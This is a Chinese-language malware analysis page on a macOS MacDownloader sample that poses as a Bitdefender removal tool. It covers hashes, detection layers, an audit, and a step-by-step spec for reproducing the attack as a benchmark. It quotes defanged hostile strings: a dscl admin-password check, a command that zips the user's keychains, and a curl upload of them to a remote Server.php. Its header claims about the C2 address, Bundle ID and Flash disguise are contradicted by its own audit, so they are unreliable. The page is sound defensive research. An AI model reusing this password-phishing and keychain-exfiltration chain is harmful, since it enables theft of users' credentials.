---
title: "[sample] macOS_MacDownloader_FakeBitdefenderFlash_7a9cdb9d（伊朗APT关联MacDownloader：伪装Flash与Bitdefender专杀工具+dscl验密+窃取钥匙串）"
category: 密码框诱导
platform: macOS
family: MacDownloader
sha256: 7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7
archive_sha256: 6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\7a9cdb9d608b88bd\\Bitdefender_Adware_Removal_Tool"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\MacDownloader.zip"
source_pool: ObjectiveSee_Local
attack_surface: ["macos_fake_bitdefender_installer", "keychain_credential_theft"]
coercion_mechanisms: ["admin_password_coercion", "fake_bitdefender_adware_tool_lure"]
evasion_techniques: ["unsigned_macho_payload", "dscl_authonly_password_validation"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[密码框诱导] Credential Phishing/[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证.md"
analyzed_at: 2026-12-07
wave: overnight-wave-24
track: 密码框诱导
parent_page: "wiki/[密码框诱导] Credential Phishing/[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A ArkUI 假系统密码框：伪装 Flash 更新/Bitdefender 专杀向导，弹出仿 macOS 管理员认证窗（用户名+NSSecureTextField），经 dscl 校验后窃取钥匙串并外传"
---
# [sample] macOS_MacDownloader_FakeBitdefenderFlash_7a9cdb9d（伊朗APT关联MacDownloader：伪装Flash与Bitdefender专杀工具+dscl验密+窃取钥匙串）

> **一句话画像**：伊朗定向攻击工具 `MacDownloader` 实样（`addone flashplayer.app` 内 `Info.plist` 冒充 **`Bitdefender Adware Removal Tool`**，`zenderod.Bitdefender-Adware-Removal-Tool`，290 KB）：集齐 `auth_privesc`、`dscl_pwd`、`osascript`、`remote_fetch` 与 `wallet_browser` 五大特征，借假专杀向导索要管理员口令后打包 `KeychainsFilePath` 钥匙串回传 `46[.]17[.]97[.]37/Servermac.php`。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 主载荷 SHA-256 | `7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7` |
| 归档包 SHA-256 | `6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `macOS` / `MacDownloader` |
| 样本来源池 | `ObjectiveSee_Local`（解包主载荷与原始归档均已永久落盘） |
| 样本内路径 / 体积 | `MacDownloader/addone flashplayer.app/Contents/MacOS/Bitdefender Adware Removal Tool` / `290,416` 字节 |
| 载荷形态 / 签名链 | `Mach-O x86_64` / `无签名` (`id=N/A`) |
| Bundle ID / 名称 / 隐身标记 | `zenderod.Bitdefender-Adware-Removal-Tool` / `Bitdefender Adware Removal Tool` / `LSUIElement=None` |
| 静态高敏行为命中 | `auth_privesc, dscl_pwd, osascript, remote_fetch, wallet_browser` |
| 本地解包实体路径 | [Bitdefender_Adware_Removal_Tool](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a9cdb9d608b88bd/Bitdefender_Adware_Removal_Tool) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7a9cdb9d608b88bd\Bitdefender_Adware_Removal_Tool`) |
| 本地原始加密归档包（Objective-See，密码 `infect3d`） | [MacDownloader.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/objective_see/MacDownloader.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\MacDownloader.zip`) |
| 挂载主事件档案 | [[[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证]] |

## 2. 实际攻击手法与静态逆向实证

- **五项高敏行为全命中实证**：外层应用名冒充 Flash、内部 Bundle 冒充 Bitdefender 专杀，二进制直出 `KeychainsFilePath`、`administrator privileges` 与 `Servermac.php`，是 macOS 假安全工具窃密链的教科书原型。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_fake_antivirus_and_flash_installer, macos_osascript_pwd_and_keychain_theft`
  - 诱导/胁迫机制：`fake_bitdefender_adware_removal_tool_lure, dscl_verified_admin_password_prompt`
  - 规避与对抗特征：`dual_brand_disguise_flashplayer_and_bitdefender, local_keychains_file_exfil`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：校验有效个人/壳公司 Developer ID 证书与粗糙 `com.example.www` / 盗用大厂 Bundle ID（`com.adobe.acc.installer`、`RossetaInfra`）的语义冲突、Unicode RTLO (`U+202E`) 文件名欺骗、`LSUIElement=True` 隐身 Automator 应用包、UPX 壳及扩展名-魔数背离。
  - **HSDR（高敏行为识别）**：实时阻断非浏览器进程读取 `Chrome` Safe Storage 钥匙串、执行 `xattr -c` 剥离隔离标记、无签名二进制高频调用 Solana RPC / Google Drive API 及写入 `LaunchAgents/LaunchDaemons`。
  - **page-tagger / 3B-Agent（语义研判）**：结合假 Bitdefender/Flash/改密三连框/假杀毒绑卡弹窗与后台签名主体进行联合核验，在保持良性软件 `< 1%` 误报红线下实现高召回拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 载荷为未加密的 64 位 Mach-O（magic cffaedfe），明文保留 osascript、dscl、钥匙串打包与 curl 回传命令，静态层证据链完整，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a9cdb9d608b88bd/Bitdefender_Adware_Removal_Tool)

**实证复核摘要**：字节级证据确认其为以 Bitdefender 专杀工具为名的 macOS 假杀毒向导：借 osascript 执行命令、借 dscl 校验所收集的管理员口令，随后把 /Library/Keychains 打包经 curl 上传至 192[.]168[.]3[.]217。该“验密—打包—外传”链条在明文中完整可见，静态分析深度充足。原报告所列 46[.]17[.]97[.]37/Servermac[.]php 与实测字节不符，须以 ground_truth 为准重写 IOC。

**本地磁盘实测证据锚点**：
- 磁盘实体 Bitdefender_Adware_Removal_Tool 实测 290,416 字节，SHA-256 与报告一致（7a9cdb9d…64ffb7），为 bin_certs 为空的 64 位 Mach-O（magic cffaedfe）。
- 明文含 osascript `do shell script` 拼接 curl `--data @-` 回传，表单字段为 `p1=val1&dir=%@&filename=SKeychain[.]zip&data=%@`，目标 hxxp://192[.]168[.]3[.]217/Server[.]php。
- 含 `dscl [.] -authonly %@ %@|grep failed` 口令校验与 `zip -rj /etc/kcbackup[.]cfg /Library/Keychains/` 打包命令，构成“验密—打包—外传”的钥匙串窃取闭环。

**自查纠偏记录（较旧版报告修正项）**：
- 报告所列回传地址 46[.]17[.]97[.]37/Servermac[.]php 未出现在 ground_truth；实测明文字符串为 hxxp://192[.]168[.]3[.]217/Server[.]php，IOC 必须以实测为准重写。
- Bundle ID `zenderod.Bitdefender-Adware-Removal-Tool`、`LSUIElement=None` 与 `wallet_browser` 命中无 ground_truth 事实支撑。
- “伪装 Flash 更新/Flashplayer”在 ground_truth 中无对应明文字符串，仅有主载荷名表明伪装 Bitdefender 专杀工具。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A ArkUI 假系统密码框：伪装 Flash 更新/Bitdefender 专杀向导，弹出仿 macOS 管理员认证窗（用户名+NSSecureTextField），经 dscl 校验后窃取钥匙串并外传
- **界面诱骗规格（UI 复现要素）**：窗口载体：AppKit NSAlert/NSAppleScript（类 AuthenticationController）。[实测字节] 类与方法 saveSystemInfoTo:withRootUserName:andRootPassword:、getKeychainsFilePath、uploadFile:ToServer:withTargetId:，验密命令字符串 dscl [.] -authonly %@ %@，上传地址 hxxp://192[.]168[.]3[.]217/Server[.]php，未签名无 entitlements。[同族参考] 动态伪装：标题/图标仿 'Adobe Flash Player 安装程序' 或 'Bitdefender Adware Removal Tool'，弹出仿 macOS 系统认证窗口（锁形图标+用户名/密码输入框），文案要求输入管理员名与密码以 '继续安装/清除广告软件'，按钮 OK/Cancel；dscl 校验失败则重复弹窗。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 290KB 未签名 x86_64 Mach-O，伪装 'Bitdefender Adware Removal Tool'/Flash 更新安装器（本地样本名 Bitdefender_Adware_Removal_Tool）。
- Step 2 (身份伪装/绕过): code_sig.signed=false、无 entitlements；AuthenticationController 类承载认证交互，冒充安全厂商/Adobe 引导用户授权。
- Step 3 (诱骗界面与交互): [同族参考] 弹仿 macOS 管理员认证窗（用户名+NSSecureTextField 密码框），文案要求输入管理员密码以继续安装/清除广告软件；[实测] NSAlert/NSAppleScript 类引用。
- Step 4 (关键系统API/命令调用): 以 `dscl [.] -authonly %@ %@|grep failed; then echo no; else echo ok;fi;` 校验密码；saveSystemInfoTo:withRootUserName:andRootPassword: 保存 root 凭据；getKeychainsFilePath 定位钥匙串；NSAppleScript 执行脚本。
- Step 5 (窃密/持久化/外传): 收集钥匙串与系统信息，uploadFile:ToServer:withTargetId: 上传至 hxxp://192[.]168[.]3[.]217/Server[.]php。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- `-[AuthenticationController saveSystemInfoTo:withRootUserName:andRootPassword:]`（捕获并保存 root 用户名/密码）
- `-[AuthenticationController getKeychainsFilePath]` 与 `uploadFile:ToServer:withTargetId:`（钥匙串定位与外传）
- high_value_strings：`dscl [.] -authonly %@ %@|grep failed; then echo no; else echo ok;fi;`（管理员密码校验）
- `_OBJC_CLASS_$_NSAlert`/`_OBJC_CLASS_$_NSAppleScript` 引用 + code_sig.signed=false、entitlements 为空（原生弹窗能力、未签名）

> **静态 vs 动态边界诚实声明**：AuthenticationController 类、saveSystemInfoTo:withRootUserName:andRootPassword:、getKeychainsFilePath、dscl 验密与上传方法均为字节实证；弹窗逐字文案、钥匙串打包格式及外传协议未从静态明文还原，按同族 MacDownloader 动态链补注 [同族参考]。
<!-- HARMONYOS_REPRO_END -->
